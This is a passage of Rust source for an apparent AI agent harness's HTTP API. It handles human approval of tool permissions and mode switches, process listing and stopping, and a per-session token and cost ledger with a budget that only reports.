                        // completion all reach the open page. The counter is
                        // not consumed here, so this changes nothing about how
                        // many retries run.
                        let ac = { st.state.config.read().await.auto_continue.clone() };
                        let attempts_left = {
                            let lock = st.state.auto_continue_attempts.read().await;
                            let used = lock.get(&st.session_id).copied().unwrap_or(0);
                            ac.enabled && used < ac.max_attempts
                        };
                        if !attempts_left {
                            return None;
                        }
                    }
                    continue;
                }
                Ok(Err(tokio::sync::broadcast::error::RecvError::Closed)) => return None,
            }
        }
    });

    Ok(Sse::new(stream).keep_alive(KeepAlive::new().interval(Duration::from_secs(15))))
}

#[derive(Deserialize)]
pub struct PermissionDecisionRequest {
    pub approved: bool,
    /// "Approve and always allow": stop asking for this tool in this session.
    #[serde(default)]
    pub always_allow: bool,
}

pub async fn decide_permission(
    State(state): State<AppState>,
    Path(perm_id): Path<String>,
    Json(payload): Json<PermissionDecisionRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    // "Approve & always allow" records an in-memory allowlist entry for the
    // session, so a chatty tool (bash) is not re-prompted on every call.
    let always_allow_tool = if payload.approved && payload.always_allow {
        state.permission_tool_for(&perm_id).await
    } else {
        None
    };
    let always_session = if always_allow_tool.is_some() {
        state.permission_session_for(&perm_id).await
    } else {
        None
    };
    if let (Some(tool), Some(session_id)) = (always_allow_tool, always_session) {
        state.allow_tool_for_session(&session_id, &tool).await;
    }
    // An approved `request_path_access` grants THAT folder to THIS session.
    // The decision is made here, by the human's answer - never by the tool's own
    // arguments, which the model controls.
    if payload.approved {
        let tool = state.permission_tool_for(&perm_id).await;
        if tool.as_deref() == Some("request_path_access") {
            if let (Some(session_id), Some(path)) = (
                state.permission_session_for(&perm_id).await,
                state.permission_path_for(&perm_id).await,
            ) {
                let folder = std::path::PathBuf::from(&path);
                let resolved = folder
                    .canonicalize()
                    .unwrap_or_else(|_| folder.clone());
                state
                    .grant_session_path_access(&session_id, &resolved, true)
                    .await;
                if payload.always_allow {
                    state
                        .allow_tool_for_session(&session_id, "request_path_access")
                        .await;
                }
            }
        }
    }

    if state
        .resolve_permission(&perm_id, payload.approved, payload.always_allow)
        .await
    {
        return Ok(Json(serde_json::json!({
            "status": "resolved",
            "approved": payload.approved,
            "always_allowed": payload.approved && payload.always_allow
        })));
    }
    let remote_server_id = {
        let mut routes = state.remote_perm_routes.write().await;
        routes.remove(&perm_id)
    };
    if let Some(srv_id) = remote_server_id {
        let srv_opt = {
            let conf = state.config.read().await;
            conf.servers.iter().find(|s| s.id == srv_id).cloned()
        };
        if let Some(srv) = srv_opt {
            let forwarded = crate::remote::forward_remote_permission_decision_with(
                &srv,
                &perm_id,
                payload.approved,
                payload.always_allow,
            )
            .await;
            if forwarded.is_ok() {
                return Ok(Json(serde_json::json!({
                    "status": "forwarded",
                    "server_id": srv_id,
                    "approved": payload.approved,
                    "always_allowed": payload.always_allow
                })));
            }
        }
    }
    Err(ApiError::from((StatusCode::NOT_FOUND, "Permission request not found".to_string())))
}

#[derive(Deserialize)]
pub struct ModeSwitchDecisionRequest {
    pub approved: bool,
}

/// `POST /api/sessions/:id/mode-switch/:request_id/decision` - a human's answer
/// to an agent-requested mode switch.
///
/// This resolves the waiter and nothing else: the tool that made the request
/// applies the flag when it receives the answer, so there is one apply path and
/// the endpoint cannot set a mode the request did not name.
pub async fn decide_mode_switch(
    State(state): State<AppState>,
    Path((id, request_id)): Path<(String, String)>,
    Json(payload): Json<ModeSwitchDecisionRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(owner) = state.mode_switch_session_for(&request_id).await else {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("Mode switch request '{}' not found", request_id),
        )));
    };
    if owner != id {
        return Err(ApiError::from((
            StatusCode::CONFLICT,
            format!(
                "Mode switch request '{}' belongs to session '{}', not '{}'",
                request_id, owner, id
            ),
        )));
    }
    let target = state
        .mode_switch_target_for(&request_id)
        .await
        .unwrap_or_default();
    let current = if state.session_modify_mode(&id).await.unwrap_or(false) {
        "modify"
    } else {
        "normal"
    };
    if !state.resolve_mode_switch(&request_id, payload.approved).await {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("Mode switch request '{}' is no longer pending", request_id),
        )));
    }
    let applied_mode = if payload.approved { target } else { current.to_string() };
    Ok(Json(serde_json::json!({
        "status": "resolved",
        "approved": payload.approved,
        "applied_mode": applied_mode,
    })))
}

#[derive(Deserialize)]
pub struct ModifyModeRequest {
    pub enabled: bool,
}

/// `POST /api/sessions/:id/modify-mode` - the operator's direct toggle.
///
/// Unlike the agent request this applies immediately (there is no waiter), then
/// emits the decided event so every surface repaints from one fact.
pub async fn set_modify_mode(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(payload): Json<ModifyModeRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("Session '{}' not found", id),
        )));
    }
    if !state.set_session_modify_mode(&id, payload.enabled).await {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("Session '{}' not found", id),
        )));
    }
    let applied_mode = if payload.enabled { "modify" } else { "normal" };
    state
        .emit_session_event(
            &id,
            HarnessEvent::ModeSwitchDecided {
                request_id: String::new(),
                approved: true,
                applied_mode: applied_mode.to_string(),
                reason: None,
                via: Some("operator".to_string()),
            },
        )
        .await;
    Ok(Json(serde_json::json!({
        "status": "updated",
        "id": id,
        "modify_mode": payload.enabled,
        "applied_mode": applied_mode,
    })))
}

static METRICS_SYSTEM: OnceLock<Mutex<System>> = OnceLock::new();

/// Process + install-wide cost posture.
///
/// The cost fields below are the answer to the operator's "am I paying for
/// cache / is my context being managed" question, and they are read from the
/// same process-lifetime ledger `GET /api/cost` serves. They used to live ONLY
/// inside the SSE stream: `HarnessEvent::TokenUsageUpdate` carries the cache hit
/// rate and the cost, but an operator looking at the running process (the
/// dashboard this endpoint feeds) could not see either, and neither could any
/// script polling a headless server.
#[derive(Serialize)]
pub struct MetricsResponse {
    pub process_rss_mb: f64,
    pub process_cpu_pct: f32,
    pub host_total_ram_mb: f64,
    pub host_used_ram_mb: f64,
    pub cpu_cores: usize,
    pub active_sessions_count: usize,
    pub active_subagents: usize,
    pub os_name: String,
    /// Share of prompt tokens served from cache, 0-100.
    pub cache_hit_rate_pct: f32,
    /// Tokens billed across every session this process has run.
    pub total_tokens: usize,
    pub prompt_tokens: usize,
    pub completion_tokens: usize,
    pub cached_tokens: usize,
    /// Engine-priced estimate of everything this process has spent.
    pub estimated_cost_usd: f64,
    /// How many times context has been folded, and how many messages went.
    pub compaction_count: usize,
    pub messages_folded: usize,
    /// Tokens compaction has reclaimed (`before - after`, summed).
    pub tokens_reclaimed: usize,
    /// Set when an install-wide ceiling is configured (see `COST_BUDGET_ENV`).
    pub cost_budget_usd: Option<f64>,
    pub cost_over_budget: bool,
}

pub async fn get_ui_tokens(State(state): State<AppState>) -> Json<crate::ui_infra::UiManifest> {
    let cfg = state.config.read().await.clone();
    Json(crate::ui_infra::UiManifest::for_config(&cfg))
}

pub async fn get_metrics(State(state): State<AppState>) -> Json<MetricsResponse> {
    let pid = Pid::from_u32(std::process::id());
    let (process_rss_mb, process_cpu_pct, host_total_ram_mb, host_used_ram_mb, cpu_cores) = {
        let sys_mutex = METRICS_SYSTEM.get_or_init(|| {
            let mut s = System::new();
            s.refresh_cpu();
            s.refresh_memory();
            s.refresh_process(pid);
            Mutex::new(s)
        });
        let mut sys = sys_mutex.lock().unwrap_or_else(|e| e.into_inner());
        sys.refresh_memory();
        sys.refresh_process(pid);

        let proc_info = sys.process(pid);
        let rss = proc_info
            .map(|p| p.memory() as f64 / 1024.0 / 1024.0)
            .unwrap_or(0.0);
        let cpu = proc_info.map(|p| p.cpu_usage()).unwrap_or(0.0);
        let total_ram = sys.total_memory() as f64 / 1024.0 / 1024.0;
        let used_ram = sys.used_memory() as f64 / 1024.0 / 1024.0;
        let cores = sys.cpus().len();
        (rss, cpu, total_ram, used_ram, cores)
    };

    let active_sessions_count = {
        let lock = state.sessions.read().await;
        lock.values().filter(|s| s.status == "running").count()
    };
    let active_subagents = state.total_active_subagents().await;

    let (cost_totals, cost_budget) = {
        let ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
        (ledger.install.clone(), cost_budget_usd())
    };

    let os_name = System::name().unwrap_or_else(|| "Unknown".into());

    Json(MetricsResponse {
        process_rss_mb,
        process_cpu_pct,
        host_total_ram_mb,
        host_used_ram_mb,
        cpu_cores,
        active_sessions_count,
        active_subagents,
        os_name,
        cache_hit_rate_pct: cost_totals.cache_hit_rate_pct(),
        total_tokens: cost_totals.total_tokens(),
        prompt_tokens: cost_totals.prompt_tokens,
        completion_tokens: cost_totals.completion_tokens,
        cached_tokens: cost_totals.cached_tokens,
        estimated_cost_usd: cost_totals.estimated_cost_usd(),
        compaction_count: cost_totals.compactions,
        messages_folded: cost_totals.messages_folded,
        tokens_reclaimed: cost_totals.tokens_reclaimed,
        cost_over_budget: cost_budget.is_some_and(|b| cost_totals.estimated_cost_usd() >= b),
        cost_budget_usd: cost_budget,
    })
}

// ============================================================================
// Child processes: the live shell/background-job view, and stopping one
// ============================================================================

/// `GET /api/processes`: every tracked child, live and recently finished.
///
/// Bounded fields only: the registry already truncated the command and cwd at
/// the source, and the pid/exit/state are small scalars. `running` is the count
/// the composer chip shows, computed after the registry reconciled against the
/// real process table - the same snapshot the rows come from, so the count and
/// the list cannot disagree.
#[derive(Serialize)]
pub struct ProcessListResponse {
    pub processes: Vec<crate::state::ProcessEntry>,
    pub running: usize,
}

pub async fn get_processes(State(state): State<AppState>) -> Json<ProcessListResponse> {
    let mut registry = state.processes.lock().await;
    let processes = registry.list();
    let running = processes
        .iter()
        .filter(|p| p.state == ProcessState::Running)
        .count();
    Json(ProcessListResponse { processes, running })
}

/// `POST /api/processes/:id/stop`: kill one tracked child by pid.
///
/// 404 for an id that is not tracked (aged out of the recent list), 409 for one
/// that already exited. The command text never reaches the OS - only the pid
/// does (see `ProcessRegistry::stop`).
pub async fn stop_process(
    State(state): State<AppState>,
    Path(id): Path<u64>,
) -> Result<Json<crate::state::ProcessEntry>, ApiError> {
    let mut registry = state.processes.lock().await;
    match registry.stop(id) {
        Ok(entry) => Ok(Json(entry)),
        Err(ProcessStopError::NotFound) => Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("No process with id {id}"),
        ))),
        Err(ProcessStopError::AlreadyExited) => Err(ApiError::from((
            StatusCode::CONFLICT,
            "The process already exited".to_string(),
        ))),
        Err(ProcessStopError::NotKillable) => Err(ApiError::from((
            StatusCode::INTERNAL_SERVER_ERROR,
            "The operating system refused to kill the process".to_string(),
        ))),
    }
}

// ============================================================================
// Cost visibility: per-session + install-wide token, cache and compaction
// accounting, and the reporting half of a cost ceiling (wave 8I)
// ============================================================================
//
// `HarnessEvent::TokenUsageUpdate` already carries `current_context_tokens`,
// `max_context_tokens`, `prompt_tokens`, `completion_tokens`, `total_tokens`,
// `cached_tokens`, `cache_hit_rate_pct` and `estimated_cost_usd`, and
// `MemoryCompacted` already carries `messages_folded` plus the before/after token
// counts. All four of the operator's blind spots are therefore not missing DATA
// but missing RETENTION:
//
//   1. Per-session cost. `loop_runner` accumulates `session_prompt_tokens`,
//      `session_completion_tokens` and `session_cached_tokens` as LOCALS of
//      `run_with_messages` and prices them into the event. They die with the
//      run, so there is no "this session has cost $X of a $Y budget" and no way
//      to ask after the fact.
//   2. Cache hit rate. It is a field of a stream event, so it is readable only
//      while a turn is running.
//   3. Compaction accounting. Worse than uninstrumented:
//      `AppState::compact_session_memory` DRAINS the session's event history and
//      leaves a single marker event behind, so compaction destroys the evidence
//      of the turns that preceded it. A context budget that is being exhausted
//      rather than managed looks exactly like one that is working.
//   4. No cost ceiling. Nothing anywhere holds a budget, a warning threshold or
//      a stop.
//
// The accumulation below is deliberately minimal and sits entirely in this file:
// every event that passes through the session event sink (`spawn_session_turn`)
// is folded into a process-lifetime ledger, and `GET /api/cost` reads it back.
// Nothing in the engine is touched.

/// The engine's own price assumptions, in USD per token.
///
/// Restated rather than imported: `loop_runner` computes `estimated_cost_usd`
/// from two inline literals and exposes no constant. They are the same two
/// numbers, so a session total built from them matches the last
/// `TokenUsageUpdate` of a run to the cent.
pub const COST_PER_PROMPT_TOKEN_USD: f64 = 0.000_000_15;
pub const COST_PER_COMPLETION_TOKEN_USD: f64 = 0.000_000_60;

/// The environment variable that sets an install-wide cost ceiling, in USD.
///
/// It is read per request rather than cached, so an operator can tighten or
/// clear it without a restart, and it needs no config field (this module's file
/// budget does not extend to `config.rs`).
pub const COST_BUDGET_ENV: &str = "HARNESS_COST_BUDGET_USD";

/// The fraction of the budget at which the operator is WARNED - not stopped.
/// Enforcement is the engine's job (see `cost_budget_status`).
pub const COST_WARNING_THRESHOLD_PCT: f64 = 80.0;

/// Accumulated token / cache / compaction accounting for one session, or for
/// the install as a whole.
#[derive(Debug, Clone, Default, Serialize)]
pub struct SessionCostRollup {
    pub prompt_tokens: usize,
    pub completion_tokens: usize,
    pub cached_tokens: usize,
    /// How many `TokenUsageUpdate` samples this is built from: one per model
    /// round-trip, so it is the number of times the session has paid.
    pub model_turns: usize,
    pub compactions: usize,
    pub messages_folded: usize,
    /// Tokens compaction reclaimed, summed as `before_tokens - after_tokens`.
    /// This is the number that separates a context budget that is being MANAGED
    /// from one that is being EXHAUSTED.
    pub tokens_reclaimed: usize,
    pub last_compaction_reason: String,
    /// The context window as of the last sample. A point-in-time pair rather
    /// than an accumulator, which is why it is never summed install-wide.
    pub current_context_tokens: usize,
    pub max_context_tokens: usize,
    /// The prompt size of the MOST RECENT model call. `prompt_tokens` is
    /// cumulative within a run, so this is its delta under the same restart
    /// rule as the totals: the provider's own count when it reported usage,
    /// the harness estimate when it did not. Point-in-time, like the context
    /// window, so it is never summed and never leaks into `totals_json`; the
    /// context breakdown serves it so the popover can show a measured prompt
    /// rather than only an estimate.
    #[serde(skip)]
    pub last_request_prompt_tokens: Option<usize>,
    /// The previous sample's running totals. The engine's counters are
    /// CUMULATIVE within one run and restart at zero on the next run of the
    /// same session, so a sample BELOW the previous one means "a new run
    /// started" and its whole value is that run's own total - not zero.
    #[serde(skip)]
    last_prompt_tokens: usize,
    #[serde(skip)]
    last_completion_tokens: usize,
    #[serde(skip)]
    last_cached_tokens: usize,
}

impl SessionCostRollup {
    pub fn total_tokens(&self) -> usize {
        self.prompt_tokens + self.completion_tokens
    }

    /// Share of prompt tokens served from cache, 0-100.
    ///
    /// Derived from the accumulated totals rather than copied from the last
    /// sample's field, so a session's number is one number for the whole
    /// session rather than the last run's.
    pub fn cache_hit_rate_pct(&self) -> f32 {
        if self.prompt_tokens == 0 {
            0.0
        } else {
            ((self.cached_tokens as f64 / self.prompt_tokens as f64) * 100.0).clamp(0.0, 100.0) as f32
        }
    }

    /// Engine-priced estimate, from the accumulated totals.
    pub fn estimated_cost_usd(&self) -> f64 {
        self.prompt_tokens as f64 * COST_PER_PROMPT_TOKEN_USD
            + self.completion_tokens as f64 * COST_PER_COMPLETION_TOKEN_USD
    }

    /// The accumulated totals as a JSON object, without the two point-in-time
    /// context-window fields (they are meaningless once more than one session is
    /// involved, and a sum of them would be a lie).
    pub fn totals_json(&self) -> serde_json::Value {
        serde_json::json!({
            "model_turns": self.model_turns,
            "prompt_tokens": self.prompt_tokens,
            "completion_tokens": self.completion_tokens,
            "total_tokens": self.total_tokens(),
            "cached_tokens": self.cached_tokens,
            "cache_hit_rate_pct": self.cache_hit_rate_pct(),
            "estimated_cost_usd": self.estimated_cost_usd(),
            "compactions": self.compactions,
            "messages_folded": self.messages_folded,
            "tokens_reclaimed": self.tokens_reclaimed,
            "last_compaction_reason": self.last_compaction_reason,
        })
    }

    /// Fold one `TokenUsageUpdate` sample in, converting the engine's running
    /// total into a delta.
    ///
    /// Public so the accounting can be exercised directly: a test that proves
    /// the delta and price math through the HTTP surface has to share this
    /// process's single ledger with every other test.
    pub fn fold_token_usage(
        &mut self,
        prompt_tokens: usize,
        completion_tokens: usize,
        cached_tokens: usize,
        current_context_tokens: usize,
        max_context_tokens: usize,
    ) {
        self.last_request_prompt_tokens = Some(cumulative_delta(prompt_tokens, self.last_prompt_tokens));
        self.prompt_tokens += cumulative_delta(prompt_tokens, self.last_prompt_tokens);
        self.completion_tokens +=
            cumulative_delta(completion_tokens, self.last_completion_tokens);
        self.cached_tokens += cumulative_delta(cached_tokens, self.last_cached_tokens);
        self.last_prompt_tokens = prompt_tokens;
        self.last_completion_tokens = completion_tokens;
        self.last_cached_tokens = cached_tokens;
        self.model_turns += 1;
        self.current_context_tokens = current_context_tokens;
        self.max_context_tokens = max_context_tokens;
    }

    /// Fold one `MemoryCompacted` event in. Public for the same reason as
    /// `fold_token_usage`.
    pub fn fold_compaction(
        &mut self,
        before_tokens: usize,
        after_tokens: usize,
        messages_folded: usize,
        reason: &str,
    ) {
        self.compactions += 1;
        self.messages_folded += messages_folded;
        self.tokens_reclaimed += before_tokens.saturating_sub(after_tokens);
        self.last_compaction_reason = reason.to_string();
    }
}

/// Turn the engine's cumulative counters into this sample's contribution.
///
/// A value at or above the previous one is a running total that grew, so the
/// delta is the difference. A value below it is a NEW RUN of the same session:
/// the runners reset their counters to zero and climb again, and the whole
/// value is that run's own total. Treating that as zero would make the second
/// turn of a multi-turn session free.
///
/// Public for the same reason as the two fold methods: the multi-run case is
/// the one an aggregate most easily gets wrong, and it deserves a direct test.
pub fn cumulative_delta(new: usize, last: usize) -> usize {
    if new >= last {
        new - last
    } else {
        new
    }
}

/// Process-lifetime ledger. `sessions` is per id; `install` is monotone and is
/// never pruned, because a deleted conversation's spend is still spend - an
/// install-wide total that drops when someone closes a session is worse than no
/// total at all.
#[derive(Default)]
struct CostLedger {
    sessions: HashMap<String, SessionCostRollup>,
    install: SessionCostRollup,
}

static COST_LEDGER: OnceLock<Mutex<CostLedger>> = OnceLock::new();

fn cost_ledger() -> &'static Mutex<CostLedger> {
    COST_LEDGER.get_or_init(|| Mutex::new(CostLedger::default()))
}

/// Fold one engine event into the ledger.
///
/// Called from the session event sink, which every event of a live turn passes
/// through. Only `TokenUsageUpdate` and `MemoryCompacted` move a number;
/// everything else is dropped without ever taking the lock, so a chatty
/// streaming turn pays nothing for this.
pub fn record_cost_event(session_id: &str, event: &HarnessEvent) {
    match event {
        HarnessEvent::TokenUsageUpdate {
            current_context_tokens,
            max_context_tokens,
            prompt_tokens,
            completion_tokens,
            cached_tokens,
            ..
        } => {
            let mut ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
            ledger.install.fold_token_usage(
                *prompt_tokens,
                *completion_tokens,
                *cached_tokens,
                *current_context_tokens,
                *max_context_tokens,
            );
            ledger
                .sessions
                .entry(session_id.to_string())
                .or_default()
                .fold_token_usage(
                    *prompt_tokens,
                    *completion_tokens,
                    *cached_tokens,
                    *current_context_tokens,
                    *max_context_tokens,
                );
        }
        HarnessEvent::MemoryCompacted {
            before_tokens,
            after_tokens,
            messages_folded,
            reason,
        } => {
            let mut ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
            ledger.install.fold_compaction(
                *before_tokens,
                *after_tokens,
                *messages_folded,
                reason,
            );
            ledger
                .sessions
                .entry(session_id.to_string())
                .or_default()
                .fold_compaction(*before_tokens, *after_tokens, *messages_folded, reason);
        }
        _ => {}
    }
}

/// Every per-session rollup currently held. For tests and for callers that
/// want the numbers without going through HTTP.
pub fn cost_ledger_snapshot() -> HashMap<String, SessionCostRollup> {
    cost_ledger()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .sessions
        .clone()
}

/// The install-wide rollup: monotone, and never pruned with a session.
pub fn install_cost_rollup() -> SessionCostRollup {
    cost_ledger()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .install
        .clone()
}

/// Drop the rollups of ids that are neither a live session nor a live server
/// run, so a long-lived process cannot grow one entry per conversation ever
/// opened. Returns how many were dropped. The install-wide total is untouched.
pub fn prune_cost_ledger(live: &std::collections::HashSet<String>) -> usize {
    let mut ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
    let before = ledger.sessions.len();
    ledger.sessions.retain(|id, _| live.contains(id));
    before - ledger.sessions.len()
}

/// The install-wide ceiling, if one is configured.
pub fn cost_budget_usd() -> Option<f64> {
    std::env::var(COST_BUDGET_ENV)
        .ok()
        .and_then(|raw| raw.trim().parse::<f64>().ok())
        .filter(|v| v.is_finite() && *v > 0.0)
}

/// The pure half of the cost ceiling: given a budget and what has been spent,
/// say where the operator stands.
///
/// This is deliberately a pure function of its two arguments - the handler only
/// has to fetch them - so the 80% warning and the over-budget line can be
/// tested without mutating the process environment (which would race the other
/// tests in this binary).
///
/// `enforced: false` is the honest answer to "does this stop anything": a
/// ceiling that actually halts a turn has to be raised inside the agent loop,
/// before the model call that would breach it, and `src/engine/loop_runner.rs`
/// is not this module's file to edit.
pub fn cost_budget_status(budget_usd: Option<f64>, used_usd: f64) -> serde_json::Value {
    let used = if used_usd.is_finite() && used_usd > 0.0 {
        used_usd
    } else {
        0.0
    };
    let pct_used = budget_usd.filter(|b| *b > 0.0).map(|b| used / b * 100.0);
    serde_json::json!({
        "budget_usd": budget_usd,
        "used_usd": used,
        "remaining_usd": budget_usd.map(|b| (b - used).max(0.0)),
        "pct_used": pct_used,
        "warning_threshold_pct": COST_WARNING_THRESHOLD_PCT,
        "warning": pct_used.is_some_and(|p| p >= COST_WARNING_THRESHOLD_PCT),
        "over_budget": pct_used.is_some_and(|p| p >= 100.0),
        "source": if budget_usd.is_some() { COST_BUDGET_ENV } else { "unset" },
        "enforced": false,
        "enforcement_note": "Reporting only. A ceiling that stops a turn has to be enforced inside the agent loop (src/engine/loop_runner.rs) before the model call that would breach it; that file is owned elsewhere, so this reports where the operator stands and nothing more."
    })
}

/// `GET /api/cost` - per-session and install-wide token / cost summary.
///
/// Read from the process-lifetime ledger fed by the session event sink, so it
/// answers for a session after its run has ended - which nothing else could do,
/// because the engine's accumulators are locals of the run.
///
/// Shape follows this repo's list convention (a wrapper object carrying the
/// array), not the create convention (a nested object): a bare array here would
/// leave nowhere to put the install-wide total, and `install` is the field the
/// operator actually reads first.
pub async fn get_cost(State(state): State<AppState>) -> Json<serde_json::Value> {
    // Prune first, against live sessions AND live server runs, so an id that
    // can never be inspected again stops costing memory. The install-wide
    // rollup is not pruned, by design.
    let live = {
        // Two separate scopes rather than one: taking the sessions lock and the
        // server-runs lock together would invent a lock order that no other
        // code in the crate honours.
        let mut live = std::collections::HashSet::new();
        {
            let sessions = state.sessions.read().await;
            live.extend(sessions.keys().cloned());
        }
        {
            let runs = state.server_runs.read().await;
            live.extend(runs.keys().cloned());
        }
        live
    };
    prune_cost_ledger(&live);

    let (sessions, install) = {
        let ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
        (ledger.sessions.clone(), ledger.install.clone())
    };

    let mut install_json = install.totals_json();
    if let Some(obj) = install_json.as_object_mut() {
        obj.insert("sessions_tracked".to_string(), serde_json::json!(sessions.len()));
    }

    let mut rows: Vec<serde_json::Value> = sessions
        .iter()
        .map(|(id, rollup)| {
            let mut row = serde_json::Map::new();
            row.insert("session_id".to_string(), serde_json::json!(id));
            row.insert(
                "current_context_tokens".to_string(),
                serde_json::json!(rollup.current_context_tokens),
            );
            row.insert(
                "max_context_tokens".to_string(),
                serde_json::json!(rollup.max_context_tokens),
            );
            if let Some(obj) = rollup.totals_json().as_object() {
                row.extend(obj.clone());
            }
            serde_json::Value::Object(row)
        })
        .collect();
    // Most expensive first: the answer to "what is costing me money" should not
    // require reading the whole list.
    rows.sort_by(|a, b| {
        b["estimated_cost_usd"]
            .as_f64()
            .unwrap_or(0.0)
            .partial_cmp(&a["estimated_cost_usd"].as_f64().unwrap_or(0.0))
            .unwrap_or(std::cmp::Ordering::Equal)
    });

    Json(serde_json::json!({
        "install": install_json,
        "budget": cost_budget_status(cost_budget_usd(), install.estimated_cost_usd()),
        "sessions": rows,
    }))
}

/// `GET /api/sessions/:id/context` — what the context is MADE OF.
///
/// The ring in the composer shows a total; clicking it has to answer "what took
/// the space", and a total cannot. This walks the session's live `llm_messages`
/// and attributes each to a category the operator recognises: the system prompt,
/// their own turns, the model's replies, the skills and MCP instructions that
/// ride in the system prompt, and the tool calls with their replies.
///
/// Every ROW is an ESTIMATE, and the response says so. `estimate_message_tokens`
/// is calibrated against observed provider counts, but it is still a weighted
/// character count, not a tokeniser. The UI labels it "estimated" because a
/// confident-looking number nobody can check is worse than a hedged one.
///
/// `estimated_tokens` is the meter's estimate; `provider_prompt_tokens` is the
/// prompt size the provider itself reported for the last call, when the usage
/// stream carried one. They answer different questions - "what is in the
/// window" versus "what did the model actually receive" - so the response
/// carries both rather than passing one off as the other.
///
/// Buckets, in order: `system` (base prompt), `skills` (injected instructions),
/// `tool_schema` (the tool surface that rides every request), `user`,
/// `assistant`, `tool`. The system/skills split is by MARKER rather than by
/// inspecting content, so it reflects provenance instead of a guess.
///
/// The total is the METER's number, built the way `loop_runner` builds it: the
/// conversation estimate from [`ConversationContext::estimate_tokens`] plus the
/// schema estimate from the registry cache. The popover used to sum only the
/// messages, so it read 2,056 while the ring beside it read 7.7k - the whole
/// tool surface was missing from the breakdown, and a breakdown that does not
/// add up to the number it explains is worse than no breakdown.
pub async fn get_session_context(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
    }

    // Read config and registry BEFORE the session lock: neither has any
    // business being awaited under it, and the schema number has to be the one
    // the runner meters - the same registry, the same mode flags, the same
    // memoised estimate. `true` for subagents because this is a top-level
    // session's view, exactly as `depth < max_depth` is true for the runner
    // that meters it.
    let (knowledge_only, max_tool_output_bytes) = {
        let conf = state.config.read().await;
        (conf.knowledge_only, conf.max_tool_output_bytes)
    };
    let (_, tools_schema_tokens) = state
        .get_registry_snapshot()
        .await
        .get_tools_schema_for_mode_cached(true, knowledge_only);

    // The last model call's prompt size from the cost ledger: the provider's
    // own count when it reported usage, the harness estimate when it did not.
    // None until this process has seen a usage sample for the session, which
    // is why the UI falls back to the estimate and SAYS so rather than
    // presenting one as the other.
    let provider_prompt_tokens = {
        let ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
        ledger
            .sessions
            .get(&id)
            .and_then(|rollup| rollup.last_request_prompt_tokens)
    };

    let messages = {
        let lock = state.sessions.read().await;
        let Some(session) = lock.get(&id) else {
            return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
        };
        session.llm_messages.clone()
    };
    let message_count = messages.len();

    // One context for the whole answer: the rows and the total are read from
    // the same object with the same estimator the runner meters, so the
    // breakdown cannot disagree with itself or with the ring.
    let ctx = ConversationContext::from_messages(messages, max_tool_output_bytes);

    let mut buckets: std::collections::BTreeMap<&str, (usize, usize)> = std::collections::BTreeMap::new();
    for msg in &ctx.messages {
        let toks = crate::engine::context::estimate_message_tokens(msg);
        let bucket = if msg.role == "system" {
            if is_skill_or_mcp_instruction(msg.content.as_deref().unwrap_or("")) {
                "skills"
            } else {
                "system"
            }
        } else {
            msg.role.as_str()
        };
        let entry = buckets.entry(bucket).or_insert((0, 0));
        entry.0 += toks;
        entry.1 += 1;
    }

    let order = ["system", "skills", "tool_schema", "user", "assistant", "tool"];
    let rows: Vec<serde_json::Value> = order
        .iter()
        .map(|k| {
            if *k == "tool_schema" {
                // Not a message: one tool surface, so no message count.
                return serde_json::json!({ "bucket": k, "tokens": tools_schema_tokens, "messages": 0 });
            }
            let (toks, count) = buckets.get(*k).copied().unwrap_or((0, 0));
            serde_json::json!({ "bucket": k, "tokens": toks, "messages": count })
        })
        .collect();

    let total = ctx.estimate_tokens().saturating_add(tools_schema_tokens);
    // A census of the roles actually present: honest data the UI can show, and
    // what revealed during development that the system prompt had not reached
    // `llm_messages` yet mid-turn - the composition was answering correctly about
    // a list that did not contain one.
    let mut role_census: std::collections::BTreeMap<&str, usize> = std::collections::BTreeMap::new();
    for msg in &ctx.messages {
        *role_census.entry(msg.role.as_str()).or_insert(0) += 1;
    }
    Ok(Json(serde_json::json!({
        "session_id": id,
        "estimated_tokens": total,
        "tools_schema_tokens": tools_schema_tokens,
        // The provider's own prompt count for the last call when the usage
        // stream has one; null when it has reported nothing (the UI then shows
        // the estimate and says it is one).
        "provider_prompt_tokens": provider_prompt_tokens,
        "estimated": true,
        "method": "rows are a weighted character count, calibrated against provider counts; the provider prompt is the usage stream's own count when reported; not a tokeniser",
        "buckets": rows,
        "message_count": message_count,
        "role_census": role_census,
    })))
}

/// True when a system message is one the harness injected for a skill, an MCP
/// server or a custom tool, rather than the base prompt.
///
/// The markers are the strings the injectors write, so the split is by provenance.
/// An empty or unknown system message counts as base prompt, which is the safe
/// default: over-attributing to skills would make the ring claim instructions that
/// are not there.
fn is_skill_or_mcp_instruction(content: &str) -> bool {
    const MARKERS: &[&str] = &[
        "Skill /",
        "[SKILL",
        "MCP server tool",
        "MCP tools",
        "custom tool",
        "Custom tool",
    ];
    let head = &content[..content.len().min(400)];
    MARKERS.iter().any(|m| head.contains(m))
}

/// `GET /api/sessions/:id/cost` - one session's token / cost / compaction
/// summary, with that session's own share of the ceiling.
///
/// A session that exists but has spent nothing answers 200 with zeroes rather
/// than 404: that is the common case for a freshly created conversation, and a
/// 404 would make the endpoint unusable as a poll target. Only an unknown id is
/// an error.
pub async fn get_session_cost(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let rollup = {
